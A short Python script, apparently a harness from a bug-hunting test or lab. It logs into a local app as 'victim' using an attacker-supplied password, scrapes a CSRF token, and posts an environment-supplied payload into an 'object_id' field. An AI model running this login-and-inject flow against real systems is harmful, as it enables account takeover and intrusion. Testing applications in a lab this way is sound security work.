import http.client
import os
from http.cookies import SimpleCookie
from urllib.parse import urlencode

payload = os.environ["BUGHUNTER_PAYLOAD"]
password = os.environ["BUGHUNTER_ATTACKER_PASSWORD"]
connection = http.client.HTTPConnection("app", 8080, timeout=5)
connection.request("POST", "/login", body=urlencode({"username": "victim", "password": password}), headers={"Content-Type": "application/x-www-form-urlencoded"})
login = connection.getresponse()
login.read()
jar = SimpleCookie(login.getheader("Set-Cookie") or "")
sid = jar["sid"].value if "sid" in jar else ""
connection.request("GET", "/whoami", headers={"Cookie": "sid=" + sid} if sid else {})
identity = connection.getresponse()
lines = identity.read().decode("utf-8").splitlines()
csrf = lines[1] if len(lines) > 1 else "0" * 32
connection.request("POST", "/record", body=urlencode({"object_id": payload, "csrf": csrf}), headers={"Content-Type": "application/x-www-form-urlencoded", "Cookie": "sid=" + sid})
response = connection.getresponse()
print(response.read().decode("utf-8"), end="")
connection.close()
